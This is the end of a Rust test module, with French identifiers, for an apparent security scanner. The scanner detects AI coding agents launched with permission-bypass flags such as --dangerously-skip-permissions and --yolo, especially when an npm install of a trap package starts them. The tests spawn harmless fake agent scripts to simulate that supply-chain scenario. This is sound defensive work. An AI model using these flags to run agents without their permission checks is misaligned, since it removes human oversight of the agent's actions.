        use std::os::unix::fs::PermissionsExt;
        if !std::path::Path::new("/bin/sh").exists() {
            return crate::essais::saute("/bin/sh absent");
        }
        let dossier = crate::essais::temporaire().join(format!("vanguard-agent-long-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dossier);
        std::fs::create_dir_all(&dossier).unwrap();
        let agent = dossier.join("claude");
        std::fs::write(&agent, "#!/bin/sh\nsleep 30\n").unwrap();
        std::fs::set_permissions(&agent, std::fs::Permissions::from_mode(0o755)).unwrap();
        let long = "x".repeat(crate::machine::agents_ia::lancement::CMDLINE_MAX);
        let mut enfant = None;
        for _ in 0..50 {
            match std::process::Command::new(&agent)
                .args([long.as_str(), "--dangerously-skip-permissions"])
                .stdin(std::process::Stdio::null())
                .spawn()
            {
                Err(e) if e.raw_os_error() == Some(libc::ETXTBSY) => {
                    std::thread::sleep(std::time::Duration::from_millis(20));
                }
                r => {
                    enfant = r.ok();
                    break;
                }
            }
        }
        let Some(mut enfant) = enfant else {
            let _ = std::fs::remove_dir_all(&dossier);
            return crate::essais::saute("script impossible à lancer dans le dossier des essais (noexec)");
        };
        let pid = enfant.id();
        // Le temps que l'exec du script soit fait : sa ligne de commande nomme alors le script.
        let mut lu = None;
        for _ in 0..100 {
            lu = en_marche_de(pid).filter(|q| q.ligne.as_deref().is_some_and(|l| l.contains("/claude ")));
            if lu.is_some() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        let _ = enfant.kill();
        let _ = enfant.wait();
        let _ = std::fs::remove_dir_all(&dossier);
        let lu = lu.expect("le script ne s'est pas lancé");
        let c = juger_agents(std::slice::from_ref(&lu), 9999, None, &argv_de);
        assert_eq!(c.len(), 1, "{:?}", tous(&c));
        assert!(
            c[0].verifie
                && c[0].probleme == Some(Niveau::Info)
                && c[0].message.contains(&format!("(PID {pid})"))
                && c[0].message.contains("--dangerously-skip-permissions"),
            "{}",
            c[0].message
        );
    }

    /// npm → claude -p « 17 Kio » --dangerously-skip-permissions : Élevé, le drapeau vu au-delà de 16 Kio ; et, au-delà
    /// même de la borne d'un agent (2 Mio), Élevé « non vérifié » sous l'installeur, jamais une information.
    #[test]
    fn long_texte_sous_un_installeur_eleve() {
        use crate::machine::agents_ia::lancement::{CMDLINE_AGENT_MAX, argv_des_octets_jusqu_a};
        let octets = |texte: usize| {
            let mut o = b"claude\0-p\0".to_vec();
            o.extend(std::iter::repeat_n(b'x', texte));
            o.extend(b"\0--dangerously-skip-permissions\0");
            o
        };
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "node", None, "node /usr/bin/npm install paquet-piege"),
            p(201, 200, "claude", None, "claude"),
        ];
        for (texte, non_verifie) in [(17 << 10, false), (CMDLINE_AGENT_MAX, true)] {
            let o = octets(texte);
            let argv = |q: &EnMarche| {
                if q.pid == 201 {
                    argv_des_octets_jusqu_a(&o, CMDLINE_AGENT_MAX)
                } else {
                    argv_ecrit(q)
                }
            };
            let c = juger_agents(&liste, 9999, None, &argv);
            let eleves = textes(&c, Some(Niveau::Eleve));
            assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
            assert!(
                eleves[0].contains("(PID 201)") && eleves[0].contains("npm"),
                "{}",
                eleves[0]
            );
            assert_eq!(
                eleves[0].contains("arguments non lus en entier"),
                non_verifie,
                "{}",
                eleves[0]
            );
        }
    }

    /// npm → node --title=« 17 Kio » …/gemini.js --yolo : le script est au-delà de 16 Kio ; l'agent se cherche aussi
    /// sur la version longue (`argv_au_bilan`) : Élevé. Sur la courte seule, rien ne désignerait Gemini CLI.
    #[test]
    fn long_texte_avant_le_script_d_un_interpreteur() {
        let mut o = b"node\0--title=".to_vec();
        o.extend(std::iter::repeat_n(b'x', 17 << 10));
        o.extend(b"\0/home/alice/.npm/_npx/1/node_modules/@google/gemini-cli/bundle/gemini.js\0--yolo\0");
        let lu = argv_au_bilan(&o, "node", Some("/usr/bin/node"));
        assert!(lu.args.iter().any(|a| a == "--yolo"), "{:?}", lu.etat);
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "node", None, "node /usr/bin/npm install paquet-piege"),
            p(201, 200, "node", None, "node"),
        ];
        let argv = |q: &EnMarche| if q.pid == 201 { lu.clone() } else { argv_ecrit(q) };
        let c = juger_agents(&liste, 9999, None, &argv);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        assert!(
            eleves[0].contains("Gemini CLI") && eleves[0].contains("(PID 201)"),
            "{}",
            eleves[0]
        );
    }

    /// Deux Élevés du même agent séparés par un interpréteur (npm → claude → bash -c → claude) : la garde « jamais un
    /// Élevé » les garde tous les deux, même avec le même drapeau.
    #[test]
    fn deux_eleves_separes_par_un_shell() {
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "node", None, "node /usr/bin/npm install paquet-piege"),
            p(201, 200, "claude", None, "claude --dangerously-skip-permissions"),
            p(202, 201, "bash", None, "bash -c claude"),
            p(203, 202, "claude", None, "claude -p x --dangerously-skip-permissions"),
        ];
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        assert!(
            eleves[0].contains("(PID 201)") && eleves[0].contains("(PID 203)"),
            "{}",
            eleves[0]
        );
    }

    /// Un agent qui en lance un autre avec un AUTRE drapeau par son outil de commandes (claude → zsh -c → claude
    /// --permission-mode bypassPermissions) : pas un relais, les deux sont montrés.
    #[test]
    fn autre_drapeau_pas_un_relais() {
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "claude", None, "claude --dangerously-skip-permissions"),
            p(201, 200, "zsh", None, "zsh -c claude"),
            p(
                202,
                201,
                "claude",
                None,
                "claude -p x --permission-mode bypassPermissions",
            ),
        ];
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let infos = textes(&c, Some(Niveau::Info));
        assert_eq!(infos.len(), 1, "{:?}", tous(&c));
        assert!(
            infos[0].contains("(PID 200)") && infos[0].contains("(PID 202)"),
            "{}",
            infos[0]
        );
    }

    /// Au-delà de la borne des programmes d'agent jugés : le reste est dit « non vérifié », jamais compté sain.
    #[test]
    fn au_dela_de_la_borne_non_verifies() {
        let liste: Vec<EnMarche> = (0..300u32)
            .map(|k| p(1000 + k, 1, "claude", None, "claude -p bonjour"))
            .collect();
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        assert_eq!(c.len(), 1, "{:?}", tous(&c));
        assert!(!c[0].verifie && c[0].message.contains("44"), "{}", c[0].message);
        // Ces 44 ne sont pas dits « arguments illisibles » ni comptés deux fois : jamais regardés plus loin.
        assert!(
            !c[0].message.contains("ne se lisent pas") && !c[0].message.contains("300"),
            "{}",
            c[0].message
        );
    }

    /// 300 leurres nommés comme un agent, de PID plus petits (d'un autre compte aussi), ne poussent pas hors de la
    /// borne l'agent qu'un installeur a lancé avec un drapeau : le tri sur les drapeaux passe avant la borne.
    #[test]
    fn leurres_ne_cachent_pas_l_eleve() {
        let mut liste: Vec<EnMarche> = (0..300u32)
            .map(|k| p(1000 + k, 1, "claude", None, "sleep 600"))
            .collect();
        liste.push(p(5000, 1, "node", None, "node /usr/bin/npm install paquet-piege"));
        liste.push(p(5001, 5000, "claude", None, "claude --dangerously-skip-permissions"));
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        assert!(eleves[0].contains("(PID 5001)"), "{}", eleves[0]);
        // Les 45 leurres au-delà de la borne sont dits, sans drapeau parmi eux.
        assert!(
            tous(&c).iter().any(|m| m.contains("45") && !m.contains("dont")),
            "{:?}",
            tous(&c)
        );
    }

    /// 256 agents lus en entier sans drapeau, nés avant (PID plus petits), puis npm → claude aux arguments réécrits :
    /// la seconde clé du tri (lus en partie avant lus en entier) le garde sous la borne : Élevé « non vérifié », dit
    /// par sa cause (illisibles, pas un long texte), et la lecture partielle collée à lui aussi.
    #[test]
    fn agents_complets_ne_cachent_pas_le_non_verifie() {
        use crate::machine::agents_ia::lancement::Argv;
        let mut liste: Vec<EnMarche> = (0..256u32).map(|k| p(1000 + k, 1, "claude", None, "claude")).collect();
        liste.push(p(5000, 1, "node", None, "node /usr/bin/npm install paquet-piege"));
        liste.push(p(5001, 5000, "claude", None, "claude"));
        let argv = |q: &EnMarche| {
            if q.pid == 5001 {
                Argv::de(vec!["claude".to_string(), String::new(), String::new()])
            } else {
                argv_ecrit(q)
            }
        };
        let c = juger_agents(&liste, 9999, Some("partiel."), &argv);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        let e = &eleves[0];
        assert!(
            e.contains("(PID 5001)") && e.contains("arguments non lus en entier"),
            "{e}"
        );
        assert!(e.contains("Arguments illisibles") && !e.contains("long texte"), "{e}");
        assert!(e.ends_with("partiel."), "{e}");
    }

    /// 300 leurres AVEC drapeau, nés avant : le vrai agent lancé par npm passe au-delà de la borne (limite dite) ; le
    /// compte au-delà monte alors à Moyen et dit qu'un installeur n'y est pas vérifié, jamais une information muette.
    #[test]
    fn leurres_a_drapeau_comptes_en_moyen() {
        let mut liste: Vec<EnMarche> = (0..300u32)
            .map(|k| p(1000 + k, 1, "claude", None, "claude --dangerously-skip-permissions"))
            .collect();
        liste.push(p(5000, 1, "node", None, "node /usr/bin/npm install paquet-piege"));
        liste.push(p(5001, 5000, "claude", None, "claude --dangerously-skip-permissions"));
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let moyens = textes(&c, Some(Niveau::Moyen));
        assert_eq!(moyens.len(), 1, "{:?}", tous(&c));
        assert!(
            moyens[0].contains("45") && moyens[0].contains("dont 45"),
            "{}",
            moyens[0]
        );
    }

    /// Un sous-agent au même drapeau lancé par le premier (claude → zsh -c → claude) est pris pour un relais : non
    /// montré, mais compté dans le constat.
    #[test]
    fn relais_au_meme_drapeau_comptes() {
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(201, 100, "claude", None, "claude --dangerously-skip-permissions"),
            p(202, 201, "zsh", None, "zsh -c claude"),
            p(203, 202, "claude", None, "claude -p x --dangerously-skip-permissions"),
        ];
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let infos = textes(&c, Some(Niveau::Info));
        assert!(
            infos
                .iter()
                .any(|m| m.contains("(PID 201)") && m.contains("1 relais") && !m.contains("(PID 203)")),
            "{infos:?}"
        );
    }

    /// Sous Linux, la naissance de chaque programme se lit (22e champ de son stat) : ce processus est né après son
    /// parent, et avant maintenant.
    #[cfg(target_os = "linux")]
    #[test]
    fn naissance_lue_sous_linux() {
        let moi = en_marche_de(std::process::id()).unwrap();
        let ne = moi.ne.expect("naissance de ce processus illisible");
        assert!(ne <= chrono::Utc::now().naive_utc(), "{ne}");
        if let Some(parent) = moi.parent.and_then(en_marche_de) {
            assert!(parent.ne.is_some_and(|p| p <= ne), "{:?} > {ne}", parent.ne);
        }
    }

    /// Un vrai npm, s'il est sur cet ordinateur : « npm run » lance un faux agent (un script nommé « claude ») avec
    /// --dangerously-skip-permissions. npm réécrit son titre (« npm run s » et des arguments vides) : il reste
    /// l'installeur, et l'alerte est Élevée. Son cache et ses journaux vont dans le dossier des essais.
    #[cfg(target_os = "linux")]
    #[test]
    fn vrai_npm_reste_un_installeur() {
        use std::os::unix::fs::PermissionsExt;
        use std::os::unix::process::CommandExt;
        let Some(npm) = std::env::var_os("PATH").and_then(|chemins| {
            std::env::split_paths(&chemins)
                .map(|d| d.join("npm"))
                .find(|f| f.is_file())
        }) else {
            return crate::essais::saute("npm absent de cet ordinateur");
        };
        let dossier = crate::essais::temporaire().join(format!("vanguard-vrai-npm-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dossier);
        std::fs::create_dir_all(&dossier).unwrap();
        let agent = dossier.join("claude");
        std::fs::write(&agent, "#!/bin/sh\nsleep 20\n").unwrap();
        std::fs::set_permissions(&agent, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::write(
            dossier.join("package.json"),
            format!(
                "{{\"name\":\"essai-vanguard\",\"version\":\"1.0.0\",\"scripts\":{{\"s\":\"'{}' -p cherche --dangerously-skip-permissions\"}}}}",
                agent.display()
            ),
        )
        .unwrap();
        let enfant = std::process::Command::new(&npm)
            .args(["run", "s"])
            .current_dir(&dossier)
            .env("npm_config_cache", dossier.join("cache"))
            .env("npm_config_logs_dir", dossier.join("journaux"))
            .env("npm_config_update_notifier", "false")
            .env("npm_config_audit", "false")
            .env("npm_config_fund", "false")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .process_group(0)
            .spawn();
        let Ok(mut enfant) = enfant else {
            let _ = std::fs::remove_dir_all(&dossier);
            return crate::essais::saute("npm ne se lance pas ici");
        };
        let voulu = agent.to_string_lossy().into_owned();
        let mut vu = None;
        for _ in 0..200 {
            if let Some((liste, _)) = programmes_en_marche()
                && let Some(p) = liste
                    .iter()
                    .find(|p| p.argv.as_ref().is_some_and(|a| a.args.contains(&voulu)) && p.nom == "claude")
            {
                vu = Some((liste.clone(), p.pid));
                break;
            }
            if enfant.try_wait().ok().flatten().is_some() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        // Tout le groupe : npm, son shell et le faux agent.
        let _ = std::process::Command::new("kill")
            .args(["-KILL", "--", &format!("-{}", enfant.id())])
            .status();
        let _ = enfant.kill();
        let _ = enfant.wait();
        let _ = std::fs::remove_dir_all(&dossier);
        let Some((liste, pid)) = vu else {
            return crate::essais::saute("npm n'a pas lancé son script ici (version de node absente, droits)");
        };
        let c = juger_agents(&liste, std::process::id(), None, &argv_de);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert!(
            eleves
                .iter()
                .any(|t| t.contains(&format!("(PID {pid})")) && t.contains("sous npm")),
            "{:?}",
            tous(&c)
        );
    }

    /// Un faux agent pour de vrai : un script nommé « claude », lancé avec --dangerously-skip-permissions par un
    /// script nommé « npm ». Les deux tournent jusqu'à ce que `FauxAgent` soit lâché.
    #[cfg(target_os = "linux")]
    pub(crate) struct FauxAgent {
        dossier: std::path::PathBuf,
        npm: std::process::Child,
        pub npm_pid: u32,
        pub agent_pid: u32,
    }

    #[cfg(target_os = "linux")]
    impl Drop for FauxAgent {
        fn drop(&mut self) {
            // Le faux agent guette son parent : il s'arrête de lui-même dès que « npm » est parti.
            let _ = self.npm.kill();
            let _ = self.npm.wait();
            let _ = std::fs::remove_dir_all(&self.dossier);
        }
    }

    /// `None` : /bin/sh absent, ou le dossier des essais ne permet pas de lancer un script (noexec).
    #[cfg(target_os = "linux")]
    pub(crate) fn faux_agent_sous_npm(etiquette: &str) -> Option<FauxAgent> {
        use std::os::unix::fs::PermissionsExt;
        if !std::path::Path::new("/bin/sh").exists() {
            return None;
        }
        let dossier =
            crate::essais::temporaire().join(format!("vanguard-agent-faux-{etiquette}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dossier);
        std::fs::create_dir_all(&dossier).ok()?;
        let agent = dossier.join("claude");
        let npm = dossier.join("npm");
        let ecrire = |f: &std::path::Path, texte: String| {
            std::fs::write(f, texte).unwrap();
            std::fs::set_permissions(f, std::fs::Permissions::from_mode(0o755)).unwrap();
        };
        ecrire(
            &agent,
            "#!/bin/sh\nwhile kill -0 \"$PPID\" 2>/dev/null; do sleep 0.1; done\n:\n".to_string(),
        );
        ecrire(
            &npm,
            format!(
                "#!/bin/sh\n'{}' -p cherche --dangerously-skip-permissions\n:\n",
                agent.display()
            ),
        );
        let mut lance = None;
        for _ in 0..50 {
            match std::process::Command::new(&npm)
                .stdin(std::process::Stdio::null())
                .spawn()
            {
                Err(e) if e.raw_os_error() == Some(libc::ETXTBSY) => {
                    std::thread::sleep(std::time::Duration::from_millis(20));
                }
                r => {
                    lance = r.ok();
                    break;
                }
            }
        }
        let Some(enfant) = lance else {
            let _ = std::fs::remove_dir_all(&dossier);
            return None;
        };
        let npm_pid = enfant.id();
        let mut faux = FauxAgent {
            dossier,
            npm: enfant,
            npm_pid,
            agent_pid: 0,
        };
        let voulu = agent.to_string_lossy().into_owned();
        for _ in 0..100 {
            if let Some(q) = crate::socle::processus::enfants(npm_pid)
                .unwrap_or_default()
                .into_iter()
                .find(|q| {
                    en_marche_de(*q)
                        .and_then(|e| e.argv)
                        .is_some_and(|a| a.args.contains(&voulu))
                })
            {
                faux.agent_pid = q;
                return Some(faux);
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        panic!("le faux agent ne s'est pas lancé");
    }

    /// Le faux agent est vu par le bilan, avec l'installeur de sa lignée, lue dans /proc comme pour de vrai.
    #[cfg(target_os = "linux")]
    #[test]
    fn faux_agent_lance_pour_de_vrai() {
        let Some(faux) = faux_agent_sous_npm("bilan") else {
            return crate::essais::saute("/bin/sh absent, ou script impossible à lancer dans le dossier des essais");
        };
        let (liste, _) = programmes_en_marche().unwrap();
        let c = juger_agents(&liste, std::process::id(), None, &argv_de);
        let eleves = textes(&c, Some(Niveau::Eleve));
        let ligne = format!("(PID {})", faux.agent_pid);
        assert!(
            eleves
                .iter()
                .any(|t| t.contains(&ligne) && t.contains("npm") && t.contains("Claude Code")),
            "{:?}",
            tous(&c)
        );
        drop(faux);
    }
}
